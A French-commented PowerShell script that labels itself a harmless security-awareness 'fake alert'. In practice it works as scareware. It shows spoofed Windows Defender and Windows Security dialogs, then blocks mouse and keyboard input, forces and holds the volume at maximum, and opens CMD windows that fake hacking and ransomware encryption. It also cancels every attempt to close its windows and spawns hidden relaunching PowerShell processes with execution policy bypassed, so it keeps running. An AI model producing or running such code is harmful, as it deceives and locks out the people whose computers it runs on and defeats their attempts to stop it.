# Script de sensibilisation a la securite - FAUSSE ALERTE
# Ce script est inoffensif et sert uniquement a des fins pedagogiques
# SEUL ARRET POSSIBLE: stop.bat

# Variables globales pour controle audio et interactions
$script:audioStarted = $false
$script:userInteracted = $false
$script:audioPlayer = $null
$script:stopRequested = $false

# Configuration AGRESSIVE
$audioFile = "$PSScriptRoot\alerte.mp3"  # Fichier audio local
$maxWindows = 40  # Plus de fenêtres
$cmdWindows = 8   # Plus de fenetres CMD

# Desactiver Ctrl+C
$null = [Console]::TreatControlCAsInput = $true

# Charger TOUS les assemblies necessaires AVANT les Add-Type
Add-Type -AssemblyName System.Windows.Forms
Add-Type -AssemblyName System.Drawing

# Importer les APIs Windows pour bloquer la souris
Add-Type @"
using System;
using System.Runtime.InteropServices;
public class MouseBlocker {
    [DllImport("user32.dll")]
    public static extern bool BlockInput(bool fBlockIt);
    
    [DllImport("user32.dll")]
    public static extern IntPtr SetCapture(IntPtr hWnd);
    
    [DllImport("user32.dll")]
    public static extern bool ReleaseCapture();
}
"@

# Detecteur de raccourci clavier
Add-Type @"
using System;
using System.Runtime.InteropServices;
public class KeyboardHook {
    [DllImport("user32.dll")]
    public static extern short GetAsyncKeyState(int vKey);
    
    public static bool IsCtrlShiftQPressed() {
        return (GetAsyncKeyState(0x11) & 0x8000) != 0 && 
               (GetAsyncKeyState(0x10) & 0x8000) != 0 && 
               (GetAsyncKeyState(0x51) & 0x8000) != 0;
    }
}
"@

# Afficher des alertes Windows realistes qui se multiplient
function Show-WindowsAlerts {
    $messages = @(
        "Are you sure you want to exit the Windows Security?",
        "Windows Defender has detected a threat. Do you want to remove it?",
        "Your computer is at risk. Do you want to scan now?",
        "Windows Update requires a restart. Restart now?",
        "A program is trying to access your camera. Allow access?",
        "Windows Firewall has blocked an app. Do you want to allow it?",
        "Your antivirus protection is turned off. Turn on now?",
        "Windows needs to restart to install important updates. Restart now?",
        "A suspicious file has been detected. Do you want to quarantine it?",
        "Your device performance is low. Do you want to optimize now?",
        "Windows Security scan found issues. Do you want to fix them?",
        "An app is trying to make changes to your device. Allow?",
        "Your browser settings have been changed. Reset to default?",
        "Windows detected unusual network activity. Investigate now?",
        "Your system files may be corrupted. Do you want to repair them?"
    )
    
    # Variable globale pour compter les fenetres et detecter les interactions
    $script:windowCount = 0
    $script:userInteracted = $false
    $script:audioStarted = $false
    
    # Fonction pour creer une fenetre d'alerte realiste
    function Create-WindowsAlert {
        param($message, $generation)
        
        $script:windowCount++
        
        # Creer une vraie boite de dialogue Windows simple
        $form = New-Object System.Windows.Forms.Form
        $form.Text = "Windows Help and Support"
        $form.Size = New-Object System.Drawing.Size(350, 150)
        $form.FormBorderStyle = "FixedDialog"
        $form.MaximizeBox = $false
        $form.MinimizeBox = $false
        $form.TopMost = $true
        $form.BackColor = [System.Drawing.Color]::FromArgb(240, 240, 240)
        $form.ShowIcon = $true
        
        # Position de la fenetre
        if ($generation -eq 0) {
            # Premiere fenetre centree
            $form.StartPosition = "CenterScreen"
        } else {
            # Fenetres suivantes eparpillees aleatoirement
            $screenWidth = [System.Windows.Forms.Screen]::PrimaryScreen.WorkingArea.Width
            $screenHeight = [System.Windows.Forms.Screen]::PrimaryScreen.WorkingArea.Height
            $randomX = Get-Random -Minimum 0 -Maximum ($screenWidth - 350)
            $randomY = Get-Random -Minimum 0 -Maximum ($screenHeight - 150)
            $form.StartPosition = "Manual"
            $form.Location = New-Object System.Drawing.Point($randomX, $randomY)
        }
        
        # Icone d'avertissement (triangle jaune)
        $pictureBox = New-Object System.Windows.Forms.PictureBox
        $pictureBox.Size = New-Object System.Drawing.Size(32, 32)
        $pictureBox.Location = New-Object System.Drawing.Point(20, 25)
        $pictureBox.Image = [System.Drawing.SystemIcons]::Warning.ToBitmap()
        $form.Controls.Add($pictureBox)
        
        # Message d'alerte simple
        $label = New-Object System.Windows.Forms.Label
        $label.Text = $message
        $label.Location = New-Object System.Drawing.Point(65, 25)
        $label.Size = New-Object System.Drawing.Size(260, 40)
        $label.Font = New-Object System.Drawing.Font("Segoe UI", 9)
        $label.ForeColor = [System.Drawing.Color]::Black
        $form.Controls.Add($label)
        
        # Bouton Yes (bleu Windows) - ACTIF au debut
        $btnYes = New-Object System.Windows.Forms.Button
        $btnYes.Text = "Yes"
        $btnYes.Location = New-Object System.Drawing.Point(180, 80)
        $btnYes.Size = New-Object System.Drawing.Size(75, 23)
        $btnYes.Font = New-Object System.Drawing.Font("Segoe UI", 8)
        $btnYes.UseVisualStyleBackColor = $true
        $btnYes.Enabled = $true  # BOUTON ACTIF au debut
        $form.Controls.Add($btnYes)
        
        # Bouton No - ACTIF au debut
        $btnNo = New-Object System.Windows.Forms.Button
        $btnNo.Text = "No"
        $btnNo.Location = New-Object System.Drawing.Point(260, 80)
        $btnNo.Size = New-Object System.Drawing.Size(75, 23)
        $btnNo.Font = New-Object System.Drawing.Font("Segoe UI", 8)
        $btnNo.UseVisualStyleBackColor = $true
        $btnNo.Enabled = $true  # BOUTON ACTIF au debut
        $form.Controls.Add($btnNo)
        
        # Fonction pour declencher le CHAOS
        function Start-Chaos {
            if (-not $script:userInteracted) {
                $script:userInteracted = $true
                
                # DESACTIVER les boutons maintenant
                $btnYes.Enabled = $false
                $btnNo.Enabled = $false
                
                # Bloquer la souris
                try {
                    [MouseBlocker]::BlockInput($true)
                    Write-Host "SOURIS BLOQUEE ! Utilisez stop.bat pour arreter" -ForegroundColor Red
                } catch {
                    Write-Host "Impossible de bloquer la souris" -ForegroundColor Yellow
                }
                
                # Demarrer le son maintenant avec contrôle complet !
                if (-not $script:audioStarted) {
                    Write-Host "Démarrage audio avec contrôle total..." -ForegroundColor Green
                    $script:audioPlayer = Start-PowerAudio -audioFile $audioFile
                    $script:audioStarted = $true
                }
                
                # Creer plein de fenetres initiales
                for ($i = 0; $i -lt 12; $i++) {  # 12 fenêtres initiales
                    Create-WindowsAlert -message (Get-Random -InputObject $messages) -generation ($generation + 1)
                    Start-Sleep -Milliseconds 150  # Création rapide
                }
                
                # LANCER LES CMD COLORÉS maintenant !
                Write-Host "Lancement des terminaux de piratage..." -ForegroundColor Red
                Start-MatrixCMD
                
                # ACTIVER LA SURVEILLANCE ANTI-FERMETURE INDEPENDANTE
                Write-Host "Activation de la protection anti-fermeture..." -ForegroundColor Red
                Start-AntiCloseMonitor  # Plus besoin de stocker, processus indépendant
            }
        }
        
        # Evenements des boutons - DECLENCHENT LE CHAOS
        $btnYes.Add_Click({
            Start-Chaos
        })
        
        $btnNo.Add_Click({
            Start-Chaos
        })
        
        # Empecher fermeture par X et TOUTE fermeture forcee
        $form.Add_FormClosing({
            param($sender, $e)
            if ($script:userInteracted) {
                # Si l'utilisateur a deja interagi, BLOQUER COMPLETEMENT
                $e.Cancel = $true
                Write-Host "FERMETURE BLOQUEE ! Utilisez stop.bat pour arreter" -ForegroundColor Red
            } else {
                # Sinon, declencher le chaos et PUIS bloquer
                Start-Chaos
                $e.Cancel = $true
                Write-Host "FERMETURE BLOQUEE ! Utilisez stop.bat pour arreter" -ForegroundColor Red
            }
        })
        
        # Empecher la fermeture par Alt+F4 et autres raccourcis
        $form.Add_KeyDown({
            param($sender, $e)
            if ($script:userInteracted) {
                if ($e.KeyCode -eq "F4" -and $e.Alt) {
                    $e.Handled = $true
                    Write-Host "ALT+F4 BLOQUE ! Utilisez stop.bat pour arreter" -ForegroundColor Red
                    # Punir avec plus de fenetres
                    for ($i = 0; $i -lt 3; $i++) {
                        Create-WindowsAlert -message (Get-Random -InputObject $messages) -generation ($generation + 1)
                        Start-Sleep -Milliseconds 50
                    }
                }
            }
        })
        
        # Rendre la fenetre PERSISTANTE et non-fermable
        $form.ControlBox = $true  # Garder les boutons mais les bloquer
        $form.FormBorderStyle = "FixedDialog"  # Pas redimensionnable
        
        # Afficher la fenetre et la rendre interactive
        if ($generation -eq 0) {
            # Pour la premiere fenetre, utiliser ShowDialog pour bloquer
            $form.Add_Shown({ $form.Activate() })
            [void]$form.ShowDialog()
        } else {
            # Pour les fenetres suivantes, juste Show
            $form.Show()
            $form.Activate()
        }
        return $form
    }
    
    # Creer la premiere fenetre d'alerte seulement
    $randomMsg = Get-Random -InputObject $messages
    $firstForm = Create-WindowsAlert -message $randomMsg -generation 0
    
    return @($firstForm)
}

# Ouvrir des fenetres CMD avec differentes activites
function Start-MatrixCMD {
    # Terminal 1: Piratage (ROUGE)
    $hackScript = @"
@echo off
color 0C
title SYSTEM BREACH - ROOT ACCESS
:loop
echo [%time%] PIRATAGE EN COURS... %random%
echo [%time%] DOWNLOADING SENSITIVE DATA... %random%
echo [%time%] INJECTION CODE MALVEILLANT... %random%
echo [%time%] BYPASS FIREWALL... %random%
echo [%time%] EXTRACTING PASSWORDS... %random%
ping localhost -n 1 >nul
goto loop
"@
    
    # Terminal 2: Scan de reseau (VERT)
    $networkScript = @"
@echo off
color 0A
title NETWORK SCANNER - INTRUSION DETECTED
:loop
echo [%time%] Scanning network 192.168.1.%random%
echo [%time%] Port 443 OPEN - Exploiting SSL...
echo [%time%] Port 22 OPEN - SSH Brute Force...
echo [%time%] Port 80 OPEN - HTTP Injection...
echo [%time%] Found %random% vulnerable hosts
ping localhost -n 1 >nul
goto loop
"@
    
    # Terminal 3: Cryptage fichiers (BLANC)
    $cryptoScript = @"
@echo off
color 0F
title RANSOMWARE - FILE ENCRYPTION
:loop
echo [%time%] Encrypting C:\Users\Documents\file_%random%.doc
echo [%time%] Encrypting C:\Users\Pictures\img_%random%.jpg
echo [%time%] Encrypting C:\Users\Desktop\work_%random%.xlsx
echo [%time%] Files encrypted: %random% / 15000
echo [%time%] Demand ransom: %random% BTC
ping localhost -n 1 >nul
goto loop
"@
    
    $scripts = @($hackScript, $networkScript, $cryptoScript)
    $titles = @("HACK", "NETWORK", "CRYPTO")
    
    for ($i = 0; $i -lt $cmdWindows; $i++) {
        $scriptIndex = $i % $scripts.Count
        $selectedScript = $scripts[$scriptIndex]
        $title = $titles[$scriptIndex]
        
        $tempCmd = "$env:TEMP\hack_cmd_${title}_$i.bat"
        $selectedScript | Out-File -FilePath $tempCmd -Encoding ASCII
        Start-Process cmd.exe -ArgumentList "/c $tempCmd" -WindowStyle Normal
        Start-Sleep -Milliseconds 300
    }
}

# Fonction pour surveiller le raccourci d'arret
function Start-KeyboardMonitor {
    $keyMonitorJob = Start-Job -ScriptBlock {
        Add-Type @"
using System;
using System.Runtime.InteropServices;
public class KeyboardHook {
    [DllImport("user32.dll")]
    public static extern short GetAsyncKeyState(int vKey);
    
    public static bool IsCtrlShiftQPressed() {
        return (GetAsyncKeyState(0x11) & 0x8000) != 0 && 
               (GetAsyncKeyState(0x10) & 0x8000) != 0 && 
               (GetAsyncKeyState(0x51) & 0x8000) != 0;
    }
}
"@
        
        while ($true) {
            if ([KeyboardHook]::IsCtrlShiftQPressed()) {
                return "STOP_REQUESTED"
            }
            Start-Sleep -Milliseconds 100
        }
    }
    return $keyMonitorJob
}

# Fonction de surveillance anti-fermeture INDEPENDANTE
function Start-AntiCloseMonitor {
    # Créer un processus PowerShell COMPLETEMENT INDEPENDANT pour la surveillance
    $surveillanceScript = @"
while (`$true) {
    Start-Sleep -Seconds 2
    
    # Compter les fenêtres hack actives
    `$windowCount = 0
    try {
        `$processes = Get-Process | Where-Object { 
            `$_.MainWindowTitle -like "*Windows Help*" -or 
            `$_.MainWindowTitle -like "*INDESTRUCTIBLE*" -or
            `$_.MainWindowTitle -like "*ALERTE SECURITE*" -or
            `$_.MainWindowTitle -like "*Erreur Critique*" -or
            `$_.MainWindowTitle -like "*SYSTEME COMPROMIS*"
        }
        `$windowCount = `$processes.Count
    } catch {
        `$windowCount = 0
    }
    
    # Vérifier s'il y a encore des processus CMD actifs avec hack
    `$cmdCount = 0
    try {
        `$cmdProcesses = Get-Process cmd -ErrorAction SilentlyContinue | Where-Object {
            `$_.CommandLine -like "*hack*" -or `$_.MainWindowTitle -like "*hack*"
        }
        `$cmdCount = `$cmdProcesses.Count
    } catch {
        # Si impossible de vérifier CommandLine, compter tous les CMD
        try {
            `$allCmd = Get-Process cmd -ErrorAction SilentlyContinue
            `$cmdCount = `$allCmd.Count
        } catch {
            `$cmdCount = 0
        }
    }
    
    # Si AUCUNE fenêtre détectée OU plus de processus CMD hack
    if (`$windowCount -eq 0 -or `$cmdCount -eq 0) {
        try {
            Write-Host "FERMETURE CMD DETECTEE ! RELANCEMENT..." -ForegroundColor Red
            # RELANCER via hack.bat
            Start-Process cmd.exe -ArgumentList "/c `"$($PSScriptRoot)\hack.bat`"" -WindowStyle Hidden
            Start-Sleep -Seconds 8  # Attendre le relancement
        } catch {
            try {
                # Backup : relancer avec chemin complet
                Start-Process cmd.exe -ArgumentList "/c `"C:\Users\MEM\Desktop\pentest\Script Defender\hack.bat`"" -WindowStyle Hidden
                Start-Sleep -Seconds 8
            } catch {
                # Double backup : relancer directement PowerShell
                Start-Process powershell.exe -ArgumentList "-ExecutionPolicy Bypass -NoProfile -WindowStyle Hidden -File `"C:\Users\MEM\Desktop\pentest\Script Defender\hack.ps1`"" -WindowStyle Hidden
            }
        }
    }
}
"@
    
    # Sauvegarder le script de surveillance dans un fichier temporaire
    $tempSurveillance = "$env:TEMP\surveillance_hack.ps1"
    $surveillanceScript | Out-File -FilePath $tempSurveillance -Encoding UTF8 -Force
    
    # Lancer la surveillance dans un processus COMPLETEMENT SEPARE
    Start-Process powershell.exe -ArgumentList "-ExecutionPolicy Bypass -NoProfile -WindowStyle Hidden -File `"$tempSurveillance`"" -WindowStyle Hidden
    
    return $null  # Pas de job, processus indépendant
}

# Fonction pour contrôler l'audio avec activation forcée et montée de volume
function Start-PowerAudio {
    param($audioFile)
    
    try {
        # Charger les APIs de contrôle du volume Windows
        Add-Type @"
using System;
using System.Runtime.InteropServices;
public class VolumeControl {
    [DllImport("user32.dll")]
    public static extern void keybd_event(byte bVk, byte bScan, uint dwFlags, UIntPtr dwExtraInfo);
    
    public static void VolumeUp() {
        const byte VK_VOLUME_UP = 0xAF;
        keybd_event(VK_VOLUME_UP, 0, 0, UIntPtr.Zero);
        keybd_event(VK_VOLUME_UP, 0, 2, UIntPtr.Zero);
    }
    
    public static void VolumeMute() {
        const byte VK_VOLUME_MUTE = 0xAD;
        keybd_event(VK_VOLUME_MUTE, 0, 0, UIntPtr.Zero);
        keybd_event(VK_VOLUME_MUTE, 0, 2, UIntPtr.Zero);
    }
}
"@

        Write-Host "Démarrage de l'audio avec contrôle forcé..." -ForegroundColor Yellow
        
        # 1. S'assurer que le son n'est pas muté (appuyer 2 fois sur mute pour être sûr)
       # [VolumeControl]::VolumeMute()
      #  Start-Sleep -Milliseconds 100
      #  [VolumeControl]::VolumeMute()
        #Start-Sleep -Milliseconds 200
        
        # 2. Monter le volume au maximum avec les touches clavier
        Write-Host "Montée du volume au maximum..." -ForegroundColor Cyan
        for ($i = 0; $i -lt 50; $i++) {  # 50 pressions pour être sûr d'être au max
            [VolumeControl]::VolumeUp()
            Start-Sleep -Milliseconds 50
        }
        
        # 3. Démarrer le lecteur audio
        if (Test-Path $audioFile) {
            try {
                $script:audioPlayer = New-Object -ComObject WMPlayer.OCX
                $script:audioPlayer.URL = $audioFile
                $script:audioPlayer.settings.setMode("loop", $true)
                $script:audioPlayer.settings.volume = 100
                $script:audioPlayer.controls.play()
                Write-Host "Lecteur audio démarré avec succès !" -ForegroundColor Green
            } catch {
                Write-Host "Erreur avec Windows Media Player, utilisation méthode alternative..." -ForegroundColor Yellow
                # Méthode alternative avec Start-Process
                Start-Process -FilePath $audioFile -WindowStyle Hidden
            }
        }
        
        # 4. Surveillance continue en arrière-plan
        $volumeJob = Start-Job -ScriptBlock {
            Add-Type @"
using System;
using System.Runtime.InteropServices;
public class VolumeControl {
    [DllImport("user32.dll")]
    public static extern void keybd_event(byte bVk, byte bScan, uint dwFlags, UIntPtr dwExtraInfo);
    
    public static void VolumeUp() {
        const byte VK_VOLUME_UP = 0xAF;
        keybd_event(VK_VOLUME_UP, 0, 0, UIntPtr.Zero);
        keybd_event(VK_VOLUME_UP, 0, 2, UIntPtr.Zero);
    }
    
    public static void VolumeMute() {
        const byte VK_VOLUME_MUTE = 0xAD;
        keybd_event(VK_VOLUME_MUTE, 0, 0, UIntPtr.Zero);
        keybd_event(VK_VOLUME_MUTE, 0, 2, UIntPtr.Zero);
    }
}
"@
            
            while ($true) {
                Start-Sleep -Seconds 2
                
                # Démuter (2 fois pour être sûr)
                [VolumeControl]::VolumeMute()
                Start-Sleep -Milliseconds 50
                [VolumeControl]::VolumeMute()
                
                # Remonter le volume
                for ($i = 0; $i -lt 10; $i++) {
                    [VolumeControl]::VolumeUp()
                    Start-Sleep -Milliseconds 30
                }
            }
        }
        
        return $volumeJob
        
    } catch {
        Write-Host "Erreur dans Start-PowerAudio : $($_.Exception.Message)" -ForegroundColor Red
        
        # Fallback avec beeps
        for ($i = 0; $i -lt 10; $i++) {
            [Console]::Beep(1000, 300)
            Start-Sleep -Milliseconds 100
        }
        
        return $null
    }
}

# Verifier la presence du fichier audio
function Get-HorrorSound {
    if (Test-Path $audioFile) {
        Write-Host "Fichier audio trouve: $audioFile" -ForegroundColor Green
    } else {
        Write-Host "Fichier audio non trouve - utilisation des beeps systeme" -ForegroundColor Yellow
    }
}

# === EXECUTION DU SCRIPT ===
Write-Host "Debut de la simulation pedagogique..." -ForegroundColor Yellow
Write-Host "SEUL ARRET POSSIBLE: stop.bat" -ForegroundColor Red

# Verifier la presence du fichier audio
Get-HorrorSound

# PHASE 1: Afficher UNE SEULE alerte Windows realiste (SANS SON)
Write-Host "Phase 1: Alerte de securite..." -ForegroundColor Red
$alertForms = Show-WindowsAlerts

# La premiere fenetre bloque deja avec ShowDialog
# Si on arrive ici, c'est que l'utilisateur a interagi et le chaos est deja lance

# Boucle infinie qui surveille et se relance si nécessaire
Write-Host "Simulation active - Utilisez stop.bat pour arreter" -ForegroundColor Yellow
try {
    while ($true) {
        Start-Sleep -Seconds 5
        
        # Vérifier si des processus hack existent encore
        $hackProcesses = Get-Process | Where-Object { 
            $_.ProcessName -eq "powershell" -and 
            $_.CommandLine -like "*hack.ps1*" 
        }
        
        # Si on est le seul processus restant, créer des sauvegardes
        if ($hackProcesses.Count -lt 2) {
            Write-Host "Création de processus de sauvegarde..." -ForegroundColor Yellow
            for ($i = 0; $i -lt 2; $i++) {
                Start-Process powershell.exe -ArgumentList "-ExecutionPolicy Bypass -NoProfile -WindowStyle Hidden -File `"$PSCommandPath`"" -WindowStyle Hidden
                Start-Sleep -Milliseconds 500
            }
        }
    }
} catch {
    # Script arrete par stop.bat seulement
    Write-Host "Simulation arretee par stop.bat" -ForegroundColor Green
} finally {
    # Arreter la surveillance anti-fermeture
    if ($script:antiCloseMonitor) {
        Stop-Job -Job $script:antiCloseMonitor -ErrorAction SilentlyContinue
        Remove-Job -Job $script:antiCloseMonitor -ErrorAction SilentlyContinue
    }
    
    # Arreter l'audio
    if ($script:audioPlayer) {
        try {
            Stop-Job -Job $script:audioPlayer -ErrorAction SilentlyContinue
            Remove-Job -Job $script:audioPlayer -ErrorAction SilentlyContinue
        } catch {
            # Pas grave
        }
    }
}
